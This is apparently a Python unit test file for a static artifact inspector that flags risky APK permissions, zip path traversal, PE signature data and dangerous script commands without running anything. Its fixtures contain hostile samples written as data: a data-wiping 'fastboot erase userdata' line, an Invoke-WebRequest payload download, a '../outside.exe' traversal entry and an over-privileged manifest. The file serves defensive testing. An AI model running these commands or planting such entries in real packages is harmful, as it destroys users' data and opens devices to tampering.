import tempfile
import unittest
from unittest.mock import Mock
import zipfile
import struct
import subprocess
from pathlib import Path

from src.core.artifact_inspector import ArtifactInspector, ArtifactInspectionError


MANIFEST = '''<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="com.example.risky" android:versionCode="4" android:versionName="1.2" android:sharedUserId="android.uid.system">
    <uses-sdk android:minSdkVersion="16" android:targetSdkVersion="23" />
    <uses-permission android:name="android.permission.MANAGE_EXTERNAL_STORAGE" />
    <uses-permission android:name="android.permission.REQUEST_INSTALL_PACKAGES" />
    <application>
        <service android:name=".AccessService" android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE" />
        <provider android:name=".OpenProvider" android:authorities="com.example.risky.provider" android:exported="true" />
    </application>
</manifest>'''


def _axml_fixture():
    strings = ["manifest", "package", "versionName", "com.example.binary", "1.0",
               "uses-sdk", "minSdkVersion", "23", "application", "service",
               "name", ".AccessService", "permission", "android.permission.BIND_ACCESSIBILITY_SERVICE"]
    encoded = []
    offsets = []
    def length8(n):
        if n < 0x80:
            return bytes([n])
        return bytes([0x80 | (n >> 8), n & 0xff])
    for value in strings:
        raw = value.encode("utf-8")
        offsets.append(sum(len(x) for x in encoded))
        encoded.append(length8(len(value)) + length8(len(raw)) + raw + b"\0")
    pool_data = b"".join(encoded)
    header_size = 28
    strings_start = header_size + len(strings) * 4
    pool_size = strings_start + len(pool_data)
    pool = struct.pack("<HHIIIIII", 0x0001, header_size, pool_size, len(strings), 0, 0x100, strings_start, 0)
    pool += struct.pack("<" + "I" * len(offsets), *offsets) + pool_data

    def start(tag_index, attrs=()):
        attr_bytes = b""
        for name_index, value_index in attrs:
            attr_bytes += struct.pack("<IIIHBBI", 0xffffffff, name_index, value_index, 8, 0, 3, value_index)
        size = 36 + len(attr_bytes)
        node = struct.pack("<HHIII", 0x0102, 16, size, 1, 0xffffffff)
        ext = struct.pack("<IIHHHHHH", 0xffffffff, tag_index, 20, 20, len(attrs), 0, 0, 0)
        return node + ext + attr_bytes

    def end(tag_index):
        return struct.pack("<HHIIIII", 0x0103, 16, 24, 1, 0xffffffff, 0xffffffff, tag_index)

    chunks = [pool]
    chunks += [start(0, ((1, 3), (2, 4))),
               start(5, ((6, 7),)), end(5),
               start(8),
               start(9, ((10, 11), (12, 13))), end(9),
               end(8), end(0)]
    body = b"".join(chunks)
    return struct.pack("<HHI", 0x0003, 8, 8 + len(body)) + body


class ArtifactInspectorTests(unittest.TestCase):
    def setUp(self):
        self.inspector = ArtifactInspector()
        self.temp = tempfile.TemporaryDirectory()
        self.root = Path(self.temp.name)

    def tearDown(self):
        self.temp.cleanup()

    def make_apk(self, name="sample.apk", manifest=MANIFEST):
        path = self.root / name
        with zipfile.ZipFile(path, "w") as archive:
            archive.writestr("AndroidManifest.xml", manifest)
            archive.writestr("classes.dex", b"dex\n035\0" + b"\0" * 32)
            archive.writestr("META-INF/CERT.RSA", b"placeholder")
        return path

    def test_inspects_apk_manifest_and_reports_sensitive_permissions(self):
        report = self.inspector.inspect(self.make_apk())
        self.assertEqual(report.kind, "APK")
        self.assertEqual(report.package, "com.example.risky")
        self.assertEqual(report.version_name, "1.2")
        self.assertIn("android.permission.MANAGE_EXTERNAL_STORAGE", report.permissions)
        codes = {item.code for item in report.findings}
        self.assertIn("APK_SENSITIVE_PERMISSION", codes)
        self.assertIn("APK_LEGACY_TARGET", codes)
        self.assertIn("APK_SHARED_UID", codes)
        self.assertIn("APK_EXPORTED_COMPONENT", codes)

    def test_parses_binary_android_manifest_and_preserves_service_nesting(self):
        with zipfile.ZipFile(self.root / "binary.apk", "w") as archive:
            archive.writestr("AndroidManifest.xml", _axml_fixture())
        report = self.inspector.inspect(self.root / "binary.apk")
        self.assertEqual(report.package, "com.example.binary")
        self.assertEqual(report.version_name, "1.0")
        self.assertEqual(report.min_sdk, "23")
        self.assertIn("APK_ACCESSIBILITY_SERVICE", {item.code for item in report.findings})

    def test_zip_path_traversal_is_reported_without_extraction(self):
        path = self.root / "unsafe.zip"
        with zipfile.ZipFile(path, "w") as archive:
            archive.writestr("../outside.exe", b"not extracted")
        report = self.inspector.inspect(path)
        self.assertIn("ARCHIVE_PATH_TRAVERSAL", {item.code for item in report.findings})

    def test_archive_lists_nested_executables_but_does_not_run_them(self):
        path = self.root / "bundle.zip"
        with zipfile.ZipFile(path, "w") as archive:
            archive.writestr("tools/setup.exe", b"MZ" + b"\0" * 40)
            archive.writestr("scripts/install.ps1", "Invoke-WebRequest https://example.invalid/x")
        report = self.inspector.inspect(path)
        self.assertEqual(report.kind, "ZIP")
        self.assertIn("tools/setup.exe", report.payload_files)
        self.assertIn("SCRIPT_NETWORK_DOWNLOAD", {item.code for item in report.findings})

    def test_pe_header_reports_architecture_and_signature_presence_without_trusting_it(self):
        path = self.root / "sample.exe"
        data = bytearray(512)
        data[0:2] = b"MZ"
        data[0x3c:0x40] = (0x80).to_bytes(4, "little")
        data[0x80:0x84] = b"PE\0\0"
        data[0x84:0x86] = (0x8664).to_bytes(2, "little")
        data[0x86:0x88] = (3).to_bytes(2, "little")
        data[0x94:0x96] = (240).to_bytes(2, "little")
        opt = 0x98
        data[opt:opt+2] = (0x20b).to_bytes(2, "little")
        data[opt+112+8*4:opt+112+8*4+8] = (400).to_bytes(4, "little") + (80).to_bytes(4, "little")
        path.write_bytes(data)
        report = self.inspector.inspect(path)
        self.assertEqual(report.kind, "PE executable")
        self.assertEqual(report.architecture, "x86-64")
        self.assertTrue(report.signature_metadata_present)
        self.assertIn("PE_SIGNATURE_METADATA_PRESENT", {item.code for item in report.findings})

    def test_windows_authenticode_verification_reports_signer_without_running_target(self):
        path = self.root / "signed.exe"
        data = bytearray(512)
        data[0:2] = b"MZ"
        data[0x3c:0x40] = (0x80).to_bytes(4, "little")
        data[0x80:0x84] = b"PE\0\0"
        data[0x84:0x86] = (0x8664).to_bytes(2, "little")
        data[0x94:0x96] = (240).to_bytes(2, "little")
        opt = 0x98
        data[opt:opt+2] = (0x20b).to_bytes(2, "little")
        data[opt+112+8*4:opt+112+8*4+8] = (400).to_bytes(4, "little") + (80).to_bytes(4, "little")
        path.write_bytes(data)
        runner = Mock(return_value=subprocess.CompletedProcess(
            [], 0, '{"Status":"Valid","Message":"Signature verified.","SignerSubject":"CN=Example Publisher"}', ""
        ))
        inspector = ArtifactInspector(platform_name="nt", powershell_path="powershell.exe", runner=runner)
        report = inspector.inspect(path)
        self.assertEqual(report.signature_status, "Valid")
        self.assertEqual(report.signer_subject, "CN=Example Publisher")
        self.assertIn("PE_SIGNATURE_VALID", {item.code for item in report.findings})
        args = runner.call_args.args[0]
        self.assertEqual(args[:3], ["powershell.exe", "-NoProfile", "-NonInteractive"])
        self.assertIn("Get-AuthenticodeSignature", args[4])
        self.assertFalse(runner.call_args.kwargs.get("shell", False))

    def test_detects_msi_ole_container_without_extracting_streams(self):
        path = self.root / "setup.msi"
        path.write_bytes(bytes.fromhex("D0CF11E0A1B11AE1") + b"\0" * 64)
        report = self.inspector.inspect(path)
        self.assertEqual(report.kind, "OLE/MSI container")
        self.assertIn("OLE_CONTENT_NOT_PARSED", {item.code for item in report.findings})

    def test_reports_destructive_commands_in_scripts_without_execution(self):
        path = self.root / "flash.ps1"
        path.write_text("fastboot erase userdata\nInvoke-WebRequest https://example.invalid/payload", encoding="utf-8")
        report = self.inspector.inspect(path)
        codes = {item.code for item in report.findings}
        self.assertIn("SCRIPT_DESTRUCTIVE_DISK", codes)
        self.assertIn("SCRIPT_NETWORK_DOWNLOAD", codes)

    def test_rar_and_7z_are_identified_without_unsafe_extraction(self):
        rar = self.root / "sample.rar"
        rar.write_bytes(b"Rar!\x1a\x07\x00" + b"\0" * 20)
        seven = self.root / "sample.7z"
        seven.write_bytes(b"7z\xbc\xaf\x27\x1c" + b"\0" * 20)
        self.assertEqual(self.inspector.inspect(rar).kind, "RAR archive")
        self.assertEqual(self.inspector.inspect(seven).kind, "7-Zip archive")

    def test_rejects_missing_and_oversized_files(self):
        with self.assertRaises(ArtifactInspectionError):
            self.inspector.inspect(self.root / "missing.apk")
        path = self.root / "large.bin"
        path.write_bytes(b"x" * 32)
        inspector = ArtifactInspector(max_file_size=16)
        with self.assertRaises(ArtifactInspectionError):
            inspector.inspect(path)

    def test_crack_and_frp_names_are_provenance_warnings_not_malware_verdicts(self):
        path = self.make_apk("FRP_Bypass_crack.apk")
        report = self.inspector.inspect(path)
        codes = {item.code for item in report.findings}
        self.assertIn("PROVENANCE_UNVERIFIED", codes)
        self.assertFalse(any("malware" in item.message.casefold() for item in report.findings))


if __name__ == "__main__":
    unittest.main()
